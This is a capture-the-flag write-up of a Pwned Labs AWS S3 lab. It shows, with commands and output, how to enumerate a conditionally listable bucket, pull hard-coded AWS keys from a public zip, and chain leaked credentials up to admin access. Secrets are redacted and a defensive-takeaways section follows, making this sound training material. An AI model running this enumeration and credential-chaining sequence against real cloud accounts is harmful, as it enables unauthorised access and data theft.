# Pwned Labs — AWS S3 Enumeration Basics

> **Platform:** [Pwned Labs](https://pwnedlabs.io/) · **Lab:** [AWS S3 Enumeration Basics](https://app.pwnedlabs.io/labs/aws-s3-enumeration-basics)
> **Category:** Cloud / AWS / S3 / Enumeration · **Difficulty:** Easy · **Status:** ✅ Solved
> **Tools:** `dig`, `aws-cli`, [`s3mbura`](https://github.com/0xs3n4/s3mbura) (a tool I wrote during this lab), `unzip`

> **Spoiler / responsible-disclosure policy:** credentials, account IDs and the flag value are **redacted**.
> The goal here is to document the *method* and my learning path, not to hand out the answer. All
> activity was performed inside the authorised Pwned Labs environment.

---

## TL;DR

A public-facing website (`dev.huge-logistics.com`) is served straight out of an S3 bucket of the same name.
The bucket denies most actions anonymously, but a **condition-restricted `s3:ListBucket`** still lets an
unauthenticated user enumerate part of the tree. From there it was a chain of loot → credentials → more access:

1. **Anonymous:** conditional listing exposes `shared/hl_migration_project.zip`; inside it, a PowerShell
   migration script with **hard-coded AWS keys**.
2. **Authenticated as a low-priv user** (the leaked keys): the bucket's full layout appears, including
   `migration-files/` with a **`test-export.xml`** credentials dump.
3. **Authenticated as "AWS IT Admin"** (keys from that XML): read `admin/flag.txt`. 🏁

The interesting part isn't the flag — it's the **three privilege tiers**, each unlocked by a secret found
at the previous tier, and a couple of real-world gotchas along the way.

---

## 1. Recon — from a website to a bucket

The lab hands you a URL. Viewing the page and its **HTML source** shows the site is hosted on S3: assets
resolve under `dev.huge-logistics.com`, a classic S3 *website* bucket named after the domain.

A single `dig` confirms it and leaks the region for free:

```console
$ dig dev.huge-logistics.com
;; ANSWER SECTION:
dev.huge-logistics.com.  300  IN  CNAME  dev.huge-logistics.com.s3-website-us-east-1.amazonaws.com.
dev.huge-logistics.com.s3-website-us-east-1.amazonaws.com. 293 IN CNAME s3-website.us-east-1.amazonaws.com.
```

The CNAME spells out the hosting: `s3-website-**us-east-1**`. Region found before sending a single S3 request.

A plain `aws s3 ls` style listing returned folders — which was surprising for a "locked" bucket, and is the
thread this whole lab pulls on.

---

## 2. Tooling — why I ended up writing s3mbura

My first instinct was to reach for an existing S3 recon tool. The problem: this bucket's policy allows
`s3:ListBucket` **only when the request carries specific condition keys** (`s3:delimiter` / `s3:prefix`).
Most tools fire a plain `ListObjectsV2` with no delimiter, get a `403`, and conclude "not listable" — even
though `aws s3 ls` (which *does* send `delimiter=/` by default) works fine.

Explaining *why* that happens — not a bug, the policy simply requires a request shape that `aws s3 ls`
happens to send — became the seed of a tool of my own: **[s3mbura](https://github.com/0xs3n4/s3mbura)**, a
focused S3 auditor that is **condition-aware** and reconstructs the tree by walking those allowed shapes. By
the end of the lab I was using (and improving) it live. It's now on PyPI.

### Install note (Kali / WSL)

Kali ships an externally-managed Python, so a bare `pip install` is refused (PEP 668):

```console
$ pip install s3mbura
error: externally-managed-environment
```

The clean fixes are a venv or `pipx`:

```bash
python3 -m venv .venv && source .venv/bin/activate
pip install s3mbura
# or, isolated:  pipx install s3mbura
```

---

## 3. Anonymous enumeration

```console
$ s3mbura dev.huge-logistics.com

[INFO] Bucket exists in us-east-1 but access is denied (locked bucket)
[INFO] 15 sub-resource(s) not readable (access denied)
[INFO] No anonymous access confirmed empirically
[HIGH] Objects listable via conditioned request (delimiter='/'); recovered 7 key(s)
       fix: Confirm the conditional public listing is intended; conditional public access is still public.

=== dev.huge-logistics.com ===
  Status           exists, access denied (HTTP 403)
  Region           us-east-1 (x-amz-bucket-region header; DNS cname agrees)
  Listing          5 file(s) in 2 folder(s) via delimiter='/', prefix=''
  Denied prefixes  migration-files/, admin/

  Objects:
    admin/  (access denied)
    migration-files/  (access denied)
    shared/
      hl_migration_project.zip
    static/
      logo.png
      script.js
      style.css
    index.html
```

Two takeaways, already:

- **Conditional public access is still public.** The bucket "feels" locked (bucket-level calls all `403`),
  yet the delimiter-conditioned `ListBucket` hands an anonymous user a map of the tree.
- The map points at the loot: `admin/` and `migration-files/` are **denied** to anonymous, but
  `shared/hl_migration_project.zip` is right there and readable.

---

## 4. First loot (anonymous) — a zip full of credentials

```bash
s3mbura dev.huge-logistics.com --get shared/hl_migration_project.zip --out ~/
unzip ~/shared/hl_migration_project.zip        # -> migrate_secrets.ps1
```

> 🐛 **Gotcha I hit (and fixed in the tool):** I first ran `--get /shared/...` with a leading slash.
> S3 keys have no leading slash, so that requested a *different*, non-existent key and S3 answered the
> anonymous request with a misleading `AccessDenied`. Dropping the slash (`--get shared/...`) downloaded it.
> I patched s3mbura to normalise leading slashes so it matches the keys it prints.

`migrate_secrets.ps1` is a PowerShell migration helper with **hard-coded AWS credentials**:

```powershell
# AWS Configuration
$accessKey = "AKIA………REDACTED"
$secretKey = "………REDACTED………"
$region    = "us-east-1"
Set-AWSCredentials -AccessKey $accessKey -SecretKey $secretKey
```

---

## 5. The gotcha that cost me time — quotes in `~/.aws/credentials`

I pasted the keys into `~/.aws/credentials` **with the surrounding quotes** copied from the script:

```ini
[pwneds3]
aws_access_key_id = "AKIA………REDACTED"
aws_secret_access_key = "………REDACTED………"
```

```console
$ aws sts get-caller-identity --profile pwneds3
An error occurred (InvalidClientTokenId) ... The security token included in the request is invalid.
```

`InvalidClientTokenId` sent me chasing a "dead" key. The key was fine — **the quotes were being sent as part
of the value**. Configuring it properly (no quotes) fixed it instantly:

```console
$ aws configure --profile pwned     # paste the key WITHOUT quotes
$ aws sts get-caller-identity
# -> identity resolves to  arn:aws:iam::7949********:user/pam-test
$ aws s3 ls
AccessDenied ... user/pam-test is not authorized to perform: s3:ListAllMyBuckets
```

So the leaked key is a **valid but low-privilege** IAM user (`pam-test`). `s3:ListAllMyBuckets` is denied,
but — crucially — it can read more of *this* bucket than anonymous could.

> **Lesson:** `InvalidClientTokenId` almost always means a malformed key (stray quotes/whitespace, wrong
> field), not a revoked one. Verify with `aws configure` + `get-caller-identity` before giving up on a key.

---

## 6. Authenticated enumeration — the bucket opens up

Re-running s3mbura **signed** as `pam-test` tells a completely different story than the anonymous pass:

```console
$ s3mbura dev.huge-logistics.com --signed --profile pwned

[INFO] Bucket ACL readable; no public grants
[HIGH] Bucket policy grants public access (unconditioned)
[HIGH] S3 reports the bucket policy as PUBLIC
[MED ] Block Public Access is only partially enabled
[MED ] Server access logging is disabled
[INFO] Default encryption enabled (AES256)
[LOW ] Object versioning is not enabled
[LOW ] Object Ownership = BucketOwnerPreferred (ACLs still in effect)
[LOW ] Static website hosting is enabled
[MED ] Objects are listable; 15 key(s)

=== dev.huge-logistics.com ===
  Listing   11 file(s) in 4 folder(s)
  Objects:
    admin/
      flag.txt
      website_transactions_export.csv
    migration-files/
      AWS Secrets Manager Migration - Discovery & Design.pdf
      AWS Secrets Manager Migration - Implementation.pdf
      migrate_secrets.ps1
      test-export.xml
    shared/
      hl_migration_project.zip
    static/ ...
    index.html
```

`migration-files/` and `admin/` — invisible to anonymous — are now enumerable. `pam-test` can read
`migration-files/` (but, as it turns out, **not** `admin/` yet).

---

## 7. Credential chaining → the flag

**Tier 2 → the loot:** download the migration files as `pam-test`.

```bash
s3mbura dev.huge-logistics.com --signed --profile pwned --get migration-files/test-export.xml --out ~/
```

`test-export.xml` is a **credentials export** — an entire secrets inventory that should never have been in a
bucket:

```xml
<CredentialsExport>
  <CredentialEntry><ServiceType>Oracle Database</ServiceType> ... <Password>****</Password></CredentialEntry>
  <CredentialEntry><ServiceType>HP Server Cluster</ServiceType> ... <Password>****</Password></CredentialEntry>
  <CredentialEntry>
    <ServiceType>AWS IT Admin</ServiceType>
    <AccountID>7949********</AccountID>
    <AccessKeyID>AKIA………REDACTED</AccessKeyID>
    <SecretAccessKey>………REDACTED………</SecretAccessKey>
  </CredentialEntry>
  <CredentialEntry><ServiceType>Office 365</ServiceType> ... </CredentialEntry>
  <CredentialEntry><ServiceType>Jira</ServiceType> ... </CredentialEntry>
</CredentialsExport>
```

**Tier 3 → admin:** swap the "AWS IT Admin" keys into the profile and the last door opens.

```console
# as pam-test: still denied
$ s3mbura dev.huge-logistics.com --signed --profile pwned --get admin/flag.txt --out ~/
[fail ] admin/flag.txt: AccessDenied

# reconfigure 'pwned' with the AWS IT Admin keys from test-export.xml, then:
$ s3mbura dev.huge-logistics.com --signed --profile pwned --get admin/flag.txt --out ~/
[saved] admin/flag.txt -> /home/sena/admin/flag.txt (32 bytes)

$ cat ~/admin/flag.txt
a49f18……………………86b8      # 🏁 redacted
```

### Decoys / rabbit holes

Not every key worked — part of the exercise is telling live creds from bait:

- `shared/…/migrate_secrets.ps1` key → **valid**, `pam-test` (the useful foothold).
- `migration-files/migrate_secrets.ps1` key → **`InvalidAccessKeyId`** (decoy).
- `test-export.xml` "AWS IT Admin" key → **valid**, reaches `admin/` (the escalation).

---

## 8. The access tiers, side by side

| Identity | How obtained | Can list | Can read |
|---|---|---|---|
| **Anonymous** | — | conditional (`delimiter=/`) | `shared/`, `static/`, `index.html` |
| **`pam-test`** | hard-coded key in the public zip | full bucket | + `migration-files/` |
| **"AWS IT Admin"** | `test-export.xml` in `migration-files/` | full bucket | + `admin/flag.txt` |

Each tier's secret is stored *inside the area the previous tier can already reach* — a textbook credential
sprawl chain.

---

## 9. Defensive takeaways

What an owner of `dev.huge-logistics.com` should fix:

- **"Conditional public" is public.** Allowing `s3:ListBucket` to `*` (even gated on `s3:delimiter`/
  `s3:prefix`) still lets anonymous users enumerate. Scope the `Principal`; don't rely on condition keys as
  an access boundary. (Maps to AWS FSBP **S3.2 / S3.3**.)
- **Turn on Block Public Access — all four settings.** It was only partially enabled here, and S3 itself
  flagged the policy as `PUBLIC`.
- **Never store secrets in objects.** A migration script and an XML credentials export in a bucket is how
  one weak key becomes full compromise. Use **AWS Secrets Manager** (the irony: the PDFs literally describe
  migrating *to* Secrets Manager) and rotate anything that ever touched a bucket.
- **Least privilege.** `pam-test` could read `migration-files/`, which held the keys to `admin/`. Separate
  sensitive prefixes into their own buckets/policies; don't let a low-priv reader reach the next tier's
  secret.
- **Enable logging & versioning.** Server access logging was off, so none of this enumeration would show up
  in the bucket's own trail.

---

## Appendix — command recap

```bash
# recon
dig dev.huge-logistics.com

# setup
python3 -m venv .venv && source .venv/bin/activate
pip install s3mbura            # or: pipx install s3mbura

# anonymous
s3mbura dev.huge-logistics.com
s3mbura dev.huge-logistics.com --get shared/hl_migration_project.zip --out ~/
unzip ~/shared/hl_migration_project.zip

# authenticate with the leaked key (NO quotes in ~/.aws/credentials)
aws configure --profile pwned
aws sts get-caller-identity

# authenticated enumeration + loot
s3mbura dev.huge-logistics.com --signed --profile pwned
s3mbura dev.huge-logistics.com --signed --profile pwned --get migration-files/test-export.xml --out ~/

# escalate: reconfigure 'pwned' with the AWS IT Admin keys, then grab the flag
s3mbura dev.huge-logistics.com --signed --profile pwned --get admin/flag.txt --out ~/
```

---

*Written as part of my cloud-security CTF journey. Tool used/built: [s3mbura](https://github.com/0xs3n4/s3mbura).*
